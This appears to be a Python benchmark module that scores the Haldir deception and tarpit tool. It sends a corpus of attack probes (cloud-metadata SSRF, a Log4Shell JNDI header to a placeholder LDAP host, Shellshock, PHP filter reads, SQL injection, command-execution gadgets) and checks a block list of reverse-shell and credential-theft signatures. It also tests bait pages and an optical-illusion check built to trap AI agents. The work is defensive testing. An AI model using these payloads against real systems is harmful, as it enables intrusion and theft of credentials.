"""Attack, benign, anti-AI entrapment, cost-asymmetry, and security-boundary suites.

Implements Phase A (baseline without Haldir) and Pillars 1-4 of the Haldir
Quality Index (HQI) against a live Haldir loopback environment with zero mocks.
Pure Python 3 standard library only.
"""

from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor, as_completed
import json
import os
from pathlib import Path
import re
import shutil
import sqlite3
import subprocess
import tempfile
import time
from typing import Any
from urllib.parse import urlparse

from .harnesses import (
    HaldirLiveEnv,
    NginxAuthProxy,
    free_port,
    hmac_sha256_sig,
    http_request,
    set_toml_key,
)
from .scoring import CheckResult, ConfusionMatrix, Disqualifier, PillarScore

_TARPIT_TIMEOUT = 25.0
_FAST_TIMEOUT = 10.0

_LINK_DESCRIBEDBY_RE = re.compile(
    r'<(/[^>\s]+)>\s*;\s*[^,]*\brel\s*=\s*"?[a-z-]+"?',
    re.IGNORECASE,
)
_AUDIT_DISALLOW_RE = re.compile(r"^Disallow:\s*(/\S+)", re.MULTILINE)
_LLMS_AUDIT_RE = re.compile(r"\((/[^)\s]+)\)")
# A link in an element that no browser shows.
_ARIA_AUDIT_RE = re.compile(
    r'<(?:span|div|p|ul)[^>]*\shidden[^>]*>(?:<li>)?<a\s[^>]*href="(/[^"]+)"',
    re.IGNORECASE,
)
_HTML_COMMENT_AUDIT_RE = re.compile(
    r"<!--[^>]*?\s(?:[a-z-]+:)?(/[^\s>]+)",
    re.IGNORECASE,
)
_HREF_LINK_RE = re.compile(r'href="(/[^"#?]+)"')
# The page that asks what a picture shows: its hidden token, and the name of the field for the answer.
_CHECK_TOKEN_RE = re.compile(r'name="([^"]+)"\s+value="([^"]{24,})"')
_CHECK_ANSWER_RE = re.compile(r'name="([^"]+)"\s+value="equal"')
_AKIA_RE = re.compile(r"\bAKIA[A-Z2-7]{16}\b")
# What every decoy holds: an AWS key, a token or the hash of a password. Which one differs per node.
_SECRET_RE = re.compile(r"\bAKIA[A-Z2-7]{16}\b|[A-Za-z0-9+/_.-]{40,}")
# Names of formats that are written like links, and that no program opens.
_NAMESPACE_RE = re.compile(
    r'xmlns="http://www\.sitemaps\.org/schemas/sitemap/0\.9"|"@context":\s*"https://schema\.org"|rel="https://api\.w\.org/"'
)
_URL_RE = re.compile(
    r"(?:https?|wss?|ftp|gopher)://[^\s\"'<>()\[\]{},;\\`]+",
    re.IGNORECASE,
)

# Forbidden active/hack-back signatures mirroring haldir-core PassiveOnlySanitizer.
_FORBIDDEN_PASSIVE_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("/dev/tcp/", re.compile(r"/dev/tcp/", re.IGNORECASE)),
    ("/dev/udp/", re.compile(r"/dev/udp/", re.IGNORECASE)),
    ("mkfifo", re.compile(r"\bmkfifo\b", re.IGNORECASE)),
    ("ncat", re.compile(r"\bncat\b", re.IGNORECASE)),
    ("nc -e", re.compile(r"\bnc\s+-[a-z]*e", re.IGNORECASE)),
    ("bash -i", re.compile(r"\bbash\s+-[a-z]*i", re.IGNORECASE)),
    ("sh -i", re.compile(r"\bsh\s+-[a-z]*i", re.IGNORECASE)),
    ("powershell -enc", re.compile(r"\bpowershell(?:\.exe)?\s+-enc", re.IGNORECASE)),
    ("~/.ssh", re.compile(r"~/\.ssh", re.IGNORECASE)),
    ("~/.aws", re.compile(r"~/\.aws", re.IGNORECASE)),
    ("/etc/shadow", re.compile(r"/etc/shadow", re.IGNORECASE)),
    ("id_rsa", re.compile(r"\bid_rsa\b", re.IGNORECASE)),
    ("id_ed25519", re.compile(r"\bid_ed25519\b", re.IGNORECASE)),
    ("printenv", re.compile(r"\bprintenv\b", re.IGNORECASE)),
    ("env |", re.compile(r"\benv\s*\|", re.IGNORECASE)),
    ("OPENAI_API_KEY", re.compile(r"openai_api_key", re.IGNORECASE)),
    ("ANTHROPIC_API_KEY", re.compile(r"anthropic_api_key", re.IGNORECASE)),
)


def _decode(data: bytes) -> str:
    return data.decode("utf-8", errors="replace")


def _metric_sum(metrics_text: str, metric_name: str) -> float:
    total = 0.0
    pat = re.compile(
        rf"^{re.escape(metric_name)}(?:\{{[^}}]*\}})?\s+([-+]?[0-9]*\.?[0-9]+(?:[eE][-+]?[0-9]+)?)\s*$"
    )
    for line in metrics_text.splitlines():
        if line.startswith("#") or not line.startswith(metric_name):
            continue
        m = pat.match(line.strip())
        if m:
            total += float(m.group(1))
    return total


def _is_wordpress_maze(text: str) -> bool:
    # As JSON escapes it, too. Each node has a version and words of its own, but every WordPress has these addresses.
    return "/wp-" in text or "\\/wp-" in text or '"wp:' in text


def _is_generic_maze_or_decoy(text: str) -> bool:
    if _is_wordpress_maze(text):
        return True
    # Pages of the maze lead on to others.
    return len(_extract_links_from_maze(text, "application/json" if text.lstrip().startswith("{") else "")) >= 2


def _extract_links_from_maze(text: str, content_type: str) -> list[str]:
    links: list[str] = []
    seen: set[str] = set()
    if "application/json" in content_type.lower():
        try:
            obj = json.loads(text)
            for item in obj.get("_links", {}).get("related", []):
                href = item.get("href", "") if isinstance(item, dict) else ""
                if isinstance(href, str) and href.startswith("/") and href not in seen:
                    seen.add(href)
                    links.append(href)
            for href in obj.get("links", []):
                if isinstance(href, str) and href.startswith("/") and href not in seen:
                    seen.add(href)
                    links.append(href)
        except json.JSONDecodeError:
            pass
    for m in _HREF_LINK_RE.finditer(text):
        href = m.group(1)
        if href not in seen:
            seen.add(href)
            links.append(href)
    return links


def _send_waf_alert(
    env: HaldirLiveEnv,
    payload: dict[str, Any],
    *,
    signature: str | None = None,
    port: int | None = None,
) -> tuple[int, dict[str, str], bytes, float]:
    raw = json.dumps(payload, separators=(",", ":")).encode("utf-8")
    sig = hmac_sha256_sig(env.ingest_secret, raw) if signature is None else signature
    headers = {
        "Content-Type": "application/json",
        "X-Haldir-Signature-256": sig,
    }
    target_port = env.admin_port if port is None else port
    return http_request(
        env.host,
        target_port,
        "POST",
        "/_haldir/ingest/waf-alert",
        headers=headers,
        body=raw,
        timeout=_FAST_TIMEOUT,
    )


def _send_canary_trip_ingest(
    env: HaldirLiveEnv,
    payload: dict[str, Any],
) -> tuple[int, dict[str, str], bytes, float]:
    raw = json.dumps(payload, separators=(",", ":")).encode("utf-8")
    sig = hmac_sha256_sig(env.ingest_secret, raw)
    headers = {
        "Content-Type": "application/json",
        "X-Haldir-Signature-256": sig,
    }
    return http_request(
        env.host,
        env.admin_port,
        "POST",
        "/_haldir/ingest/canary-trip",
        headers=headers,
        body=raw,
        timeout=_FAST_TIMEOUT,
    )


def _corrupt_token_char(token: str) -> str:
    if not token:
        return "X"
    last = token[-1]
    replacement = "B" if last != "B" else "C"
    return token[:-1] + replacement


def _scan_passive_boundary(
    payloads: list[tuple[str, str]],
    allowed_hosts: set[str],
) -> list[str]:
    """Verify every decoy/maze/bait payload has zero active commands or external URLs."""
    violations: list[str] = []
    for label, whole in payloads:
        text = _NAMESPACE_RE.sub("", whole)
        for pat_name, regex in _FORBIDDEN_PASSIVE_PATTERNS:
            if regex.search(text):
                violations.append(f"{label}: forbidden active pattern `{pat_name}`")
        for m in _URL_RE.finditer(text):
            url = m.group(0)
            parsed = urlparse(url)
            scheme = (parsed.scheme or "").lower()
            host = (parsed.hostname or "").lower()
            if scheme not in ("http", "https") or host not in allowed_hosts:
                violations.append(f"{label}: disallowed outbound URL `{url}`")
    return violations


def _build_in_scope_http_probes(quick: bool) -> list[dict[str, Any]]:
    """Return the structured in-scope attack probe corpus (routes, traversal, null, exploits)."""
    probes: list[dict[str, Any]] = [
        # 5 WordPress decoy routes (seeded by `haldir init --profile wordpress`)
        {"id": "decoy_env", "kind": "route", "path": "/.env", "headers": {}},
        {"id": "decoy_wp_config", "kind": "route", "path": "/wp-config.php.bak", "headers": {}},
        {"id": "decoy_adminer", "kind": "route", "path": "/adminer.php", "headers": {}},
        {"id": "decoy_backup_sql", "kind": "route", "path": "/wp-admin/backup.sql", "headers": {}},
        {
            "id": "decoy_wp_users_export",
            "kind": "route",
            "path": "/wp-json/wp/v2/users/export",
            "headers": {},
        },
        # 2 encoded traversal probes
        {"id": "trav_double", "kind": "traversal", "path": "/%252e%252e/.env", "headers": {}},
        {
            "id": "trav_quad",
            "kind": "traversal",
            "path": "/%2525252e%2525252e/.env",
            "headers": {},
        },
        # 2 null-byte rejection probes
        {"id": "null_single", "kind": "null_byte", "path": "/%00/", "headers": {}},
        {"id": "null_double", "kind": "null_byte", "path": "/%2500/", "headers": {}},
        # 7 high-confidence exploit traps covering all 6 families
        {
            "id": "exploit_ssrf_imds",
            "kind": "exploit",
            "family": "ssrf_cloud_metadata",
            "path": "/search?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "headers": {},
        },
        {
            "id": "exploit_ssrf_gcp",
            "kind": "exploit",
            "family": "ssrf_cloud_metadata",
            "path": "/search?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
            "headers": {},
        },
        {
            "id": "exploit_jndi_hdr",
            "kind": "exploit",
            "family": "log4shell_jndi",
            "path": "/search?q=status",
            "headers": {"User-Agent": "${jndi:ldap://192.0.2.1/haldir-bench}"},
        },
        {
            "id": "exploit_shellshock_hdr",
            "kind": "exploit",
            "family": "shellshock",
            "path": "/ok",
            "headers": {"Referer": "() { :; }; echo haldir-bench"},
        },
        {
            "id": "exploit_php_filter",
            "kind": "exploit",
            "family": "php_wrapper",
            "path": "/search?page=php://filter/convert.base64-encode/resource=wp-config.php",
            "headers": {},
        },
        {
            "id": "exploit_sqli_union",
            "kind": "exploit",
            "family": "structural_sqli",
            "path": "/search?id=1+UNION+SELECT+username,password+FROM+information_schema.tables",
            "headers": {},
        },
        {
            "id": "exploit_cmd_gadget",
            "kind": "exploit",
            "family": "command_injection_gadget",
            "path": "/search?expr=Runtime.getRuntime().exec(%22id%22)",
            "headers": {},
        },
    ]
    if not quick:
        probes.extend(
            [
                {
                    "id": "exploit_sqli_pg_sleep",
                    "kind": "exploit",
                    "family": "structural_sqli",
                    "path": "/search?id=1%20or%20pg_sleep(5)",
                    "headers": {},
                },
                {
                    "id": "exploit_sqli_waitfor",
                    "kind": "exploit",
                    "family": "structural_sqli",
                    "path": "/search?id=waitfor+delay+%270:0:5%27",
                    "headers": {},
                },
                {
                    "id": "exploit_cmd_python",
                    "kind": "exploit",
                    "family": "command_injection_gadget",
                    "path": "/search?expr=__import__(%27os%27).system(%27id%27)",
                    "headers": {},
                },
                {
                    "id": "exploit_php_data",
                    "kind": "exploit",
                    "family": "php_wrapper",
                    "path": "/search?d=data://text/plain;base64,YQ==",
                    "headers": {},
                },
            ]
        )
    return probes


def _run_phase_a_baseline(
    env: HaldirLiveEnv,
    probes: list[dict[str, Any]],
) -> tuple[int, int]:
    """Send in-scope probes directly to unprotected upstream to prove 0/N baseline."""
    caught = 0
    for probe in probes:
        status, _hdrs, body, _ms = http_request(
            env.host,
            env.upstream.port,
            "GET",
            probe["path"],
            headers=dict(probe["headers"]),
            timeout=_FAST_TIMEOUT,
        )
        text = _decode(body)
        kind = probe["kind"]
        if kind == "null_byte":
            is_caught = status == 400
        elif kind == "exploit":
            is_caught = status == 403 or ("AKIA" in text)
        else:
            is_caught = status == 403 or ("AKIA" in text)
        if is_caught:
            caught += 1
    env.upstream.reset_hits()
    return caught, len(probes)


def _extract_describedby_link(hdrs: dict[str, str]) -> str:
    """Extract the path of the RFC 8288 Link header (each node has a rel of its own)."""
    link_val = hdrs.get("link", "")
    if link_val:
        m = _LINK_DESCRIBEDBY_RE.search(link_val)
        if m:
            return m.group(1)
    legacy = hdrs.get("x-api-schema-ref", "")
    if legacy.startswith("/") and len(legacy) > 1:
        return legacy
    return ""


def _discover_bait_surfaces(env: HaldirLiveEnv) -> dict[str, str]:
    """Fetch all non-destructive AI discovery bait paths from a clean unblocked IP."""
    clean_hdrs = {
        "X-Forwarded-For": "192.0.2.5",
        "User-Agent": "Mozilla/5.0 (compatible; BenchDiscovery/1.0)",
    }
    surfaces: dict[str, str] = {}

    st, _h, body, _ = http_request(
        env.host, env.http_port, "GET", "/robots.txt", headers=clean_hdrs, timeout=_FAST_TIMEOUT
    )
    robots_text = _decode(body)
    surfaces["robots_body"] = robots_text
    if st == 200:
        m = _AUDIT_DISALLOW_RE.search(robots_text)
        if m:
            surfaces["robots_path"] = m.group(1)

    st, _h, body, _ = http_request(
        env.host,
        env.http_port,
        "GET",
        "/.well-known/agent.json",
        headers=clean_hdrs,
        timeout=_FAST_TIMEOUT,
    )
    card_text = _decode(body)
    surfaces["agent_card_body"] = card_text
    if st == 200:
        try:
            card = json.loads(card_text)
            # An A2A card names the address of the agent as a whole URL.
            agent = urlparse(str(card.get("url", ""))).path
            if len(agent) > 1:
                surfaces["agent_card_path"] = agent
        except json.JSONDecodeError:
            pass

    st, _h, body, _ = http_request(
        env.host, env.http_port, "GET", "/llms.txt", headers=clean_hdrs, timeout=_FAST_TIMEOUT
    )
    llms_text = _decode(body)
    surfaces["llms_body"] = llms_text
    if st == 200:
        m = _LLMS_AUDIT_RE.search(llms_text)
        if m:
            surfaces["llms_path"] = m.group(1)

    st, hdrs, body, _ = http_request(
        env.host, env.http_port, "GET", "/", headers=clean_hdrs, timeout=_FAST_TIMEOUT
    )
    html_text = _decode(body)
    surfaces["html_body"] = html_text
    if st == 200:
        schema_ref = _extract_describedby_link(hdrs)
        if schema_ref:
            surfaces["schema_ref_header"] = schema_ref
        m_aria = _ARIA_AUDIT_RE.search(html_text)
        if m_aria:
            surfaces["aria_path"] = m_aria.group(1)
        m_comment = _HTML_COMMENT_AUDIT_RE.search(html_text)
        if m_comment:
            surfaces["html_comment_path"] = m_comment.group(1)

    st, hdrs, _body, _ = http_request(
        env.host, env.http_port, "GET", "/api/orders", headers=clean_hdrs, timeout=_FAST_TIMEOUT
    )
    if st == 200:
        json_ref = _extract_describedby_link(hdrs)
        if json_ref:
            surfaces["json_schema_ref"] = json_ref

    return surfaces


def _probe_vlm_svg_persona(
    env: HaldirLiveEnv,
) -> tuple[bool, str, float, list[tuple[str, str]]]:
    """Test the page that asks what a picture shows (directly in standalone, else via ephemeral standalone)."""
    t0 = time.perf_counter()
    samples: list[tuple[str, str]] = []
    # Avoid polluting env.upstream hit counters when running in inline mode.
    is_inline = bool(
        re.search(r'^\s*mode\s*=\s*"inline"', env.read_config_raw(), re.MULTILINE)
    )
    if not is_inline:
        check_path = _check_path(env.host, env.admin_port)
        st, _h, body, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            check_path,
            headers={"X-Forwarded-For": "198.51.100.105", "User-Agent": "VisionAgentVLM/1.0"},
            timeout=_FAST_TIMEOUT,
        )
        text = _decode(body)
        if st == 200 and "<svg" in text and _CHECK_TOKEN_RE.search(text):
            ok, detail, ms = _complete_vlm_exchange(
                env.host, env.http_port, check_path, text, samples, t0
            )
            return ok, detail, ms, samples

    # Spin up an ephemeral standalone Haldir process using the exact same binary
    # to verify the VLM SVG perceptual trap end-to-end without touching env.upstream.
    tmpdir = Path(tempfile.mkdtemp(prefix="haldir-bench-vlm-"))
    proc: subprocess.Popen[bytes] | None = None
    clean_env = {
        k: v
        for k, v in os.environ.items()
        if not k.startswith("HALDIR_")
    }
    try:
        cfg_path = tmpdir / "haldir.toml"
        data_dir = tmpdir / "data"
        init_res = subprocess.run(
            [
                env.binary_path,
                "init",
                "--profile",
                "wordpress",
                "--output",
                str(cfg_path),
                "--data-dir",
                str(data_dir),
                "--force",
            ],
            cwd=str(tmpdir),
            env=clean_env,
            capture_output=True,
            text=True,
            timeout=20.0,
            check=False,
        )
        if init_res.returncode != 0:
            return (
                False,
                f"ephemeral standalone init failed: {init_res.stderr.strip()}",
                0.0,
                samples,
            )

        http_p = free_port()
        admin_p = free_port()
        while admin_p == http_p:
            admin_p = free_port()
        check_p = free_port()
        while check_p in (http_p, admin_p):
            check_p = free_port()
        raw_cfg = cfg_path.read_text(encoding="utf-8")
        raw_cfg = set_toml_key(raw_cfg, None, "mode", '"standalone"')
        raw_cfg = set_toml_key(raw_cfg, None, "shadow_mode", "false")
        raw_cfg = set_toml_key(raw_cfg, None, "trusted_proxies", '["127.0.0.1/8"]')
        raw_cfg = set_toml_key(raw_cfg, "http", "listen_addr", f'"127.0.0.1:{http_p}"')
        raw_cfg = set_toml_key(raw_cfg, "http", "admin_listen_addr", f'"127.0.0.1:{admin_p}"')
        raw_cfg = set_toml_key(raw_cfg, "http", "check_listen_addr", f'"127.0.0.1:{check_p}"')
        raw_cfg = set_toml_key(raw_cfg, "http", "allowed_origin", f'"http://127.0.0.1:{http_p}"')
        raw_cfg = set_toml_key(raw_cfg, "http", "maze_template", '"wordpress"')
        raw_cfg = set_toml_key(raw_cfg, "http", "tarpit_sink", '"off"')
        raw_cfg = set_toml_key(raw_cfg, "ssh", "enabled", "false")
        cfg_path.write_text(raw_cfg, encoding="utf-8")

        proc = subprocess.Popen(
            [env.binary_path, "run", "--config", str(cfg_path), "--quiet"],
            cwd=str(tmpdir),
            env=clean_env,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        deadline = time.monotonic() + 10.0
        ready = False
        while time.monotonic() < deadline:
            if proc.poll() is not None:
                return False, f"ephemeral standalone exited rc={proc.returncode}", 0.0, samples
            try:
                mst, _mh, mbody, _ = http_request(
                    "127.0.0.1", admin_p, "GET", "/metrics", timeout=1.0
                )
                if mst == 200 and b"haldir_runtime_up 1" in mbody:
                    ready = True
                    break
            except Exception:
                pass
            time.sleep(0.05)
        if not ready:
            return False, "ephemeral standalone failed to become ready", 0.0, samples

        check_path = _check_path("127.0.0.1", admin_p)
        vst, _vh, vbody, _ = http_request(
            "127.0.0.1",
            http_p,
            "GET",
            check_path,
            headers={"X-Forwarded-For": "198.51.100.105", "User-Agent": "VisionAgentVLM/1.0"},
            timeout=_FAST_TIMEOUT,
        )
        vtext = _decode(vbody)
        if vst != 200 or "<svg" not in vtext:
            return (
                False,
                f"GET {check_path} returned HTTP {vst} without inline SVG",
                0.0,
                samples,
            )
        ok, detail, ms = _complete_vlm_exchange("127.0.0.1", http_p, check_path, vtext, samples, t0)
        return ok, detail, ms, samples
    finally:
        if proc is not None and proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=3.0)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=2.0)
        shutil.rmtree(tmpdir, ignore_errors=True)


def _check_path(host: str, admin_port: int) -> str:
    """Every node has this page at an address of its own, which the admin port tells."""
    status, _h, body, _ = http_request(
        host, admin_port, "GET", "/_haldir/admin/bait-snippet", timeout=_FAST_TIMEOUT
    )
    return str(json.loads(_decode(body))["check_path"]) if status == 200 else "/"


def _complete_vlm_exchange(
    host: str,
    port: int,
    check_path: str,
    verify_html: str,
    passive_payloads: list[tuple[str, str]],
    t0: float,
) -> tuple[bool, str, float]:
    passive_payloads.append(("vlm_svg_challenge", verify_html))
    m_token = _CHECK_TOKEN_RE.search(verify_html)
    m_answer = _CHECK_ANSWER_RE.search(verify_html)
    if not m_token or not m_answer:
        return False, f"token or answer field missing from {check_path}", 0.0
    token_field, token = m_token.groups()
    answer_field = m_answer.group(1)

    # Human truth answer ("a") from clean IP must be accepted without trapping.
    human_payload = json.dumps({token_field: token, answer_field: "a"}).encode("utf-8")
    hst, _hh, hbody, _ = http_request(
        host,
        port,
        "POST",
        check_path,
        headers={
            "Content-Type": "application/json",
            "X-Forwarded-For": "192.0.2.105",
            "User-Agent": "HumanBrowser/1.0",
        },
        body=human_payload,
        timeout=_FAST_TIMEOUT,
    )
    human_ok = hst == 303 and not hbody

    # VLM illusion-bias answer ("equal") traps agent into immediate passive tarpit.
    vlm_payload = json.dumps({token_field: token, answer_field: "equal"}).encode("utf-8")
    ast, _ah, abody, _ = http_request(
        host,
        port,
        "POST",
        check_path,
        headers={
            "Content-Type": "application/json",
            "X-Forwarded-For": "198.51.100.105",
            "User-Agent": "VisionAgentVLM/1.0",
        },
        body=vlm_payload,
        timeout=_TARPIT_TIMEOUT,
    )
    atext = _decode(abody)
    passive_payloads.append(("vlm_svg_tarpit_response", atext))
    vlm_trapped = (
        ast == 200
        and _is_generic_maze_or_decoy(atext)
    )
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    passed = human_ok and vlm_trapped and ("xmlns=\"http://" not in verify_html)
    detail = (
        f"svg=ok human_truth={human_ok} vlm_bias_trapped={vlm_trapped} "
        f"no_external_xmlns={'xmlns=\"http://' not in verify_html}"
    )
    return passed, detail, elapsed_ms


def _load_db_secrets(sqlite_path: Path) -> tuple[list[str], str | None]:
    """Read raw secret material (for leak checks) and active static AWS canary token."""
    secrets_list: list[str] = []
    static_akia: str | None = None
    if not sqlite_path.is_file():
        return secrets_list, static_akia
    conn = sqlite3.connect(f"file:{sqlite_path}?mode=ro", uri=True)
    try:
        cur = conn.execute(
            "SELECT kind, token, secret, revoked FROM canaries"
        )
        for kind, token, secret, revoked in cur.fetchall():
            if isinstance(secret, str) and len(secret) >= 8:
                secrets_list.append(secret)
            if kind in ("aws_access_key", "bearer_token", "api_key"):
                if isinstance(token, str) and len(token) >= 8:
                    secrets_list.append(token)
            if kind == "aws_access_key" and revoked == 0 and isinstance(token, str):
                if static_akia is None and token.startswith("AKIA"):
                    static_akia = token
    finally:
        conn.close()
    return secrets_list, static_akia


def run_attack_and_benign_suites(
    env: HaldirLiveEnv,
    nginx: NginxAuthProxy | None,
    quick: bool,
) -> tuple[int, int, ConfusionMatrix, list[PillarScore], list[Disqualifier]]:
    """Run Phase A baseline and Pillars 1-4 against a live Haldir environment."""
    disqualifiers: list[Disqualifier] = []
    confusion = ConfusionMatrix()
    passive_payloads: list[tuple[str, str]] = []
    tarpit_latencies_ms: list[float] = []
    allowed_hosts = {"127.0.0.1", "localhost", "::1"}

    # ------------------------------------------------------------------
    # Phase A: Baseline WITHOUT Haldir (direct to LoopbackUpstream)
    # ------------------------------------------------------------------
    http_probes = _build_in_scope_http_probes(quick)
    baseline_caught, baseline_total = _run_phase_a_baseline(env, http_probes)

    # Discover live AI bait paths before attack runs
    bait = _discover_bait_surfaces(env)
    for key in ("robots_body", "agent_card_body", "llms_body"):
        if bait.get(key):
            passive_payloads.append((f"discovery_{key}", bait[key]))

    # ==================================================================
    # PILLAR 1: Classification Quality (max 25.0 pts, MCC-driven)
    # ==================================================================
    p1_checks: list[CheckResult] = []
    upstream_leaks_exploits = 0

    # 1a. Decoy routes (5), encoded traversal (2), null-byte (2), exploit traps (7/11)
    route_pass = 0
    route_total = 0
    trav_pass = 0
    trav_total = 0
    null_pass = 0
    null_total = 0
    exploit_pass = 0
    exploit_total = 0
    exploit_families_caught: set[str] = set()
    probe_latencies: list[float] = []

    for idx, probe in enumerate(http_probes):
        ip = f"198.51.100.{10 + idx}"
        hdrs = {"X-Forwarded-For": ip, "User-Agent": f"BenchProbe-{probe['id']}/1.0"}
        hdrs.update(probe["headers"])
        hits_before = env.upstream.get_hits()
        st, _rh, body, ms = http_request(
            env.host, env.http_port, "GET", probe["path"], headers=hdrs, timeout=_FAST_TIMEOUT
        )
        hits_delta = env.upstream.get_hits() - hits_before
        text = _decode(body)
        probe_latencies.append(ms)

        kind = probe["kind"]
        if kind == "route":
            route_total += 1
            ok = st == 403 and hits_delta == 0
            route_pass += int(ok)
        elif kind == "traversal":
            trav_total += 1
            ok = st == 403 and hits_delta == 0
            trav_pass += int(ok)
        elif kind == "null_byte":
            null_total += 1
            ok = st == 400 and hits_delta == 0
            null_pass += int(ok)
        else:
            exploit_total += 1
            # The metadata service names its role first, and holds the keys one step below.
            is_role = probe["id"] == "exploit_ssrf_imds" and re.fullmatch(r"[\w-]{3,64}\s*", text) is not None
            ok = st == 200 and hits_delta == 0 and (_SECRET_RE.search(text) is not None or is_role)
            if ok:
                exploit_pass += 1
                exploit_families_caught.add(probe["family"])
                passive_payloads.append((probe["id"], text))
            if hits_delta > 0:
                upstream_leaks_exploits += hits_delta

        if ok:
            confusion.tp += 1
        else:
            confusion.fn += 1

    p1_checks.append(
        CheckResult(
            id="P1.decoy_routes",
            pillar="classification",
            name="WordPress decoy routes blocked",
            passed=(route_pass == route_total),
            detail=f"{route_pass}/{route_total} decoy routes blocked (403, 0 upstream hits)",
            latency_ms=sum(probe_latencies[:route_total]) / max(1, route_total),
            category="decoy_route",
        )
    )
    p1_checks.append(
        CheckResult(
            id="P1.encoding_null",
            pillar="classification",
            name="Encoded traversal & null-byte guards",
            passed=(trav_pass == trav_total and null_pass == null_total),
            detail=f"traversal={trav_pass}/{trav_total} (403), null_byte={null_pass}/{null_total} (400)",
            category="canonicalization",
        )
    )
    p1_checks.append(
        CheckResult(
            id="P1.exploit_traps",
            pillar="classification",
            name="High-confidence exploit traps (6 families)",
            passed=(exploit_pass == exploit_total and len(exploit_families_caught) == 6),
            detail=(
                f"{exploit_pass}/{exploit_total} probes trapped across "
                f"{len(exploit_families_caught)}/6 families (decoys with keys, {upstream_leaks_exploits} upstream leaks)"
            ),
            category="exploit_trap",
        )
    )

    # 1b. WAF bridge alerts (cloudflare, coraza, modsecurity) -> verify live containment
    waf_cases = [
        ("cloudflare", "198.51.100.51", "tarpit", "cf-1001", "sqli"),
        ("coraza", "198.51.100.52", None, "942100", "sqli"),
        ("modsecurity", "198.51.100.53", "drop", "944150", "jndi"),
    ]
    waf_ingested: list[tuple[str, str, str, bool]] = []
    for source, waf_ip, action, rule_id, cat in waf_cases:
        payload: dict[str, Any] = {
            "source": source,
            "rule_id": rule_id,
            "category": cat,
            "client_ip": waf_ip,
            "uri": "/api/orders",
        }
        if action is not None:
            payload["action"] = action
        st, _rh, body, _ms = _send_waf_alert(env, payload)
        expected_action = "tarpit" if action in (None, "tarpit") else "drop"
        accepted = False
        if st == 202:
            try:
                resp_json = json.loads(_decode(body))
                accepted = resp_json.get("action") == expected_action
            except json.JSONDecodeError:
                accepted = False
        waf_ingested.append((source, waf_ip, expected_action, accepted))

    # Verify WAF containment + 2 AI trap hits in parallel (avoids serial tarpit wait)
    ai_p1_targets = [
        ("p1_ai_robots", "198.51.100.61", bait.get("robots_path", "")),
        ("p1_ai_agent_card", "198.51.100.62", bait.get("agent_card_path", "")),
    ]

    hits_before_waf_ai = env.upstream.get_hits()

    def _verify_waf_followup(
        source: str, waf_ip: str, expected_action: str, accepted: bool
    ) -> tuple[str, bool, float, str]:
        if not accepted:
            return source, False, 0.0, ""
        st, _rh, body, ms = http_request(
            env.host,
            env.http_port,
            "GET",
            "/api/orders",
            headers={"X-Forwarded-For": waf_ip, "User-Agent": f"WafActor-{source}/1.0"},
            timeout=_TARPIT_TIMEOUT,
        )
        txt = _decode(body)
        if expected_action == "drop":
            return source, (st == 403), ms, ""
        return source, (st == 200 and _is_generic_maze_or_decoy(txt)), ms, txt

    def _verify_p1_ai_hit(label: str, ip: str, path: str) -> tuple[str, bool, float, str]:
        if not path:
            return label, False, 0.0, ""
        st, _rh, body, ms = http_request(
            env.host,
            env.http_port,
            "GET",
            path,
            headers={"X-Forwarded-For": ip, "User-Agent": f"AIAgent-{label}/1.0"},
            timeout=_TARPIT_TIMEOUT,
        )
        txt = _decode(body)
        return label, (st == 200 and _is_generic_maze_or_decoy(txt)), ms, txt

    waf_pass = 0
    ai_p1_pass = 0
    with ThreadPoolExecutor(max_workers=5) as pool:
        waf_futs = [pool.submit(_verify_waf_followup, *item) for item in waf_ingested]
        ai_futs = [pool.submit(_verify_p1_ai_hit, *item) for item in ai_p1_targets]
        for fut in as_completed(waf_futs):
            src, ok, ms, txt = fut.result()
            if txt:
                passive_payloads.append((f"waf_tarpit_{src}", txt))
                tarpit_latencies_ms.append(ms)
            if ok:
                waf_pass += 1
                confusion.tp += 1
            else:
                confusion.fn += 1
        for fut in as_completed(ai_futs):
            lbl, ok, ms, txt = fut.result()
            if txt:
                passive_payloads.append((lbl, txt))
                tarpit_latencies_ms.append(ms)
            if ok:
                ai_p1_pass += 1
                confusion.tp += 1
            else:
                confusion.fn += 1

    waf_ai_upstream_leaks = env.upstream.get_hits() - hits_before_waf_ai
    p1_checks.append(
        CheckResult(
            id="P1.waf_bridge",
            pillar="classification",
            name="WAF bridge alerts (Cloudflare/Coraza/ModSecurity)",
            passed=(waf_pass == len(waf_cases) and waf_ai_upstream_leaks == 0),
            detail=f"{waf_pass}/{len(waf_cases)} WAF sources enforced ({waf_ai_upstream_leaks} upstream leaks)",
            category="waf_bridge",
        )
    )
    p1_checks.append(
        CheckResult(
            id="P1.ai_trap_hits",
            pillar="classification",
            name="AI discovery-bait trap hits",
            passed=(ai_p1_pass == len(ai_p1_targets) and waf_ai_upstream_leaks == 0),
            detail=f"{ai_p1_pass}/{len(ai_p1_targets)} AI bait traps captured into zero-LLM maze",
            category="ai_trap",
        )
    )

    # 1c. Context-aware benign corpus (60 requests in --quick, 150 in --full)
    # Exact breakdown:
    #   normal browsing: 34 (quick) / 96 (full)
    #   Googlebot/2.1 obeying robots.txt: 8 (quick) / 16 (full)
    #   tricky benign inputs: 10 (quick) / 20 (full)
    #   shared-NAT legitimate peers: 8 (quick) / 18 (full)
    normal_count = 34 if quick else 96
    googlebot_crawl_count = 7 if quick else 15  # + 1 /robots.txt = 8 / 16
    tricky_repeats = 1 if quick else 2  # 10 templates * repeats = 10 / 20
    shared_nat_count = 8 if quick else 18

    benign_normal_paths = [
        ("GET", "/", b"", {}),
        ("GET", "/api/orders", b"", {"Accept": "application/json"}),
        ("GET", "/api/orders/42", b"", {"Accept": "application/json"}),
        ("GET", "/search?q=running+shoes", b"", {}),
        ("GET", "/ok", b"", {"Accept": "application/json"}),
        (
            "POST",
            "/api/orders",
            b'{"item":"widget","qty":2}',
            {"Content-Type": "application/json", "Accept": "application/json"},
        ),
    ]
    normal_fp = 0
    benign_latencies: list[float] = []
    for i in range(normal_count):
